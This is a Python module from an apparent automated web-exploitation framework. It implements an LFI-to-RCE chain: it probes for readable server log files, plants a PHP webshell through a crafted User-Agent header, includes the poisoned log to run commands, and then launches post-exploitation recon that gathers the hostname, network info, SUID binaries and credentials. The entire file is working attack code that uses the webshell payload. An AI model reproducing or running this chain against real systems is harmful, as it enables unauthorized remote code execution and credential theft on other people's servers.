"""LFI -> Log Poisoning -> RCE zinciri executor'u.

websecure.core.chain_reactor paketinin parçası (O3 bölme; ChainExploitRunner bu
mixin'lerden oluşur — metot gövdeleri değişmedi)."""
from __future__ import annotations

import re
from typing import (
    Any,
    Dict,
    Optional,
)
from websecure.core.chain_reactor._model import (
    ChainNode,
    ChainPath,
    _logger,
)
from websecure.core.chain_reactor._exec_base import _ExecutorBase


class _LFIRCEExecutor(_ExecutorBase):
    """LFI -> Log Poisoning -> RCE zinciri executor'u."""

    def _exec_lfi_to_rce(
        self,
        path: "ChainPath",
        nodes: Dict[str, "ChainNode"],
    ) -> Optional[Dict[str, Any]]:
        """
        Execute LFI -> Log Poisoning -> RCE -> Post-Exploit chain.

        Steps:
        1. Confirm LFI reads an accessible log file (apache2/nginx/auth.log).
        2. Inject PHP webshell into the log via a crafted User-Agent header.
        3. Trigger RCE by including the poisoned log via LFI parameter.
        4. Launch WebShellCommandRunner post-exploit recon chain.
        """
        lfi_node = next(
            (nodes[nid] for nid in path.node_ids if "lfi" in nodes[nid].vuln_type.lower()),
            None,
        )
        if not lfi_node:
            return None

        url = lfi_node.url
        param = lfi_node.raw.get("parameter", lfi_node.raw.get("param", "file"))

        log_candidates = [
            "/var/log/apache2/access.log",
            "/var/log/nginx/access.log",
            "/var/log/apache/access.log",
            "/var/log/httpd/access_log",
            "/usr/local/apache/log/access_log",
            "/proc/self/environ",
            "/var/log/auth.log",
        ]

        # Step 1: Find a readable log file
        log_file: Optional[str] = None
        _logger.info(f"[ChainExploitRunner] LFI→RCE: probing log files via {url}")
        for lf in log_candidates:
            try:
                r = self.session.get(
                    self._build_inject_url(url, param, lf), timeout=8
                )
                if r.status_code == 200 and any(
                    kw in r.text for kw in ("GET /", "POST /", "HTTP/1.", "PATH=", "User-Agent")
                ):
                    log_file = lf
                    _logger.info(f"[ChainExploitRunner] LFI: readable log found: {lf}")
                    break
            except Exception as _swallowed:
                _logger.debug("%s yutuldu: %r", "core.chain_reactor._exec_lfi._exec_lfi_to_rce", _swallowed)
                continue

        if not log_file:
            _logger.info("[ChainExploitRunner] LFI→RCE: no readable log file found")
            return None

        # Step 2: Poison the log with PHP webshell via User-Agent
        ws_param = "ws_cmd"
        poison_payload = (
            f"<?php if(isset($_GET['{ws_param}'])){{echo '<WS>';echo shell_exec($_GET['{ws_param}']);echo '</WS>';}} ?>"
        )
        _logger.info(f"[ChainExploitRunner] LFI→RCE: poisoning log {log_file} via User-Agent")
        try:
            self.session.get(
                url,
                headers={"User-Agent": poison_payload},
                timeout=6,
            )
        except Exception as exc:
            _logger.warning(f"[ChainExploitRunner] log poison request failed: {exc!r}")
            return None

        # Step 3: Trigger RCE via LFI include of poisoned log
        rce_url_base = self._build_inject_url(url, param, log_file)
        rce_url = f"{rce_url_base}&{ws_param}=id"
        _logger.info(f"[ChainExploitRunner] LFI→RCE: triggering via {rce_url}")
        uid_output: Optional[str] = None
        try:
            r = self.session.get(rce_url, timeout=10)
            ws_match = re.search(r"<WS>(.*?)</WS>", r.text, re.DOTALL)
            if ws_match:
                uid_output = ws_match.group(1).strip()
            else:
                # Fall back to plain uid= pattern
                uid_match = re.search(r"uid=\d+\([^)]+\)", r.text)
                if uid_match:
                    uid_output = uid_match.group(0)
        except Exception as exc:
            _logger.warning(f"[ChainExploitRunner] RCE trigger failed: {exc!r}")
            return None

        if not uid_output:
            _logger.info("[ChainExploitRunner] LFI→RCE: no RCE output detected")
            return None

        _logger.info(f"[ChainExploitRunner] LFI→RCE: RCE CONFIRMED — {uid_output!r}")

        # Step 4: Post-exploit chain via WebShellCommandRunner
        post_exploit_result: Optional[Dict[str, Any]] = None
        try:
            from websecure.core.post_exploit import WebShellCommandRunner, PostExploitChain

            _session_ref = self.session
            _rce_url_base_ref = rce_url_base
            _ws_param_ref = ws_param

            def _ws_inject(_url: str, _param: str, cmd: str) -> str:
                """Inject function for WebShellCommandRunner via LFI log poison."""
                try:
                    trigger_url = f"{_rce_url_base_ref}&{_ws_param_ref}={cmd}"
                    resp = _session_ref.get(trigger_url, timeout=12)
                    ws_m = re.search(r"<WS>(.*?)</WS>", resp.text, re.DOTALL)
                    return ws_m.group(1).strip() if ws_m else resp.text[:500]
                except Exception as _swallowed:
                    _logger.debug("%s yutuldu: %r", "core.chain_reactor._exec_lfi._ws_inject", _swallowed)
                    return ""

            runner = WebShellCommandRunner(
                inject_fn=_ws_inject,
                url=rce_url_base,
                param=ws_param,
            )
            chain = PostExploitChain()
            pe_result = chain.run(runner, url=url, method="lfi_log_poison_rce")
            post_exploit_result = {
                "user": pe_result.user,
                "os_info": pe_result.os_info,
                "hostname": pe_result.hostname,
                "network_info": pe_result.network_info,
                "suid_binaries": pe_result.suid_binaries[:10],
                "credentials_found": pe_result.credentials,
                "loot_keys": list(pe_result.loot.keys()),
            }
            _logger.info(
                f"[ChainExploitRunner] Post-exploit complete: user={pe_result.user!r}, "
                f"host={pe_result.hostname!r}"
            )
        except Exception as exc:
            _logger.warning(f"[ChainExploitRunner] post-exploit chain failed: {exc!r}")

        return {
            "type": "LFI→LogPoison→RCE Chain",
            "lfi_url": url,
            "lfi_param": param,
            "log_poisoned": log_file,
            "rce_url": rce_url,
            "rce_output": uid_output,
            "post_exploit": post_exploit_result,
            "impact": (
                f"Remote Code Execution via LFI Log Poisoning — {uid_output}"
                + (" + full post-exploit recon" if post_exploit_result else "")
            ),
            "evidence": {
                "log_file": log_file,
                "webshell_payload": poison_payload,
                "rce_proof": uid_output,
            },
        }
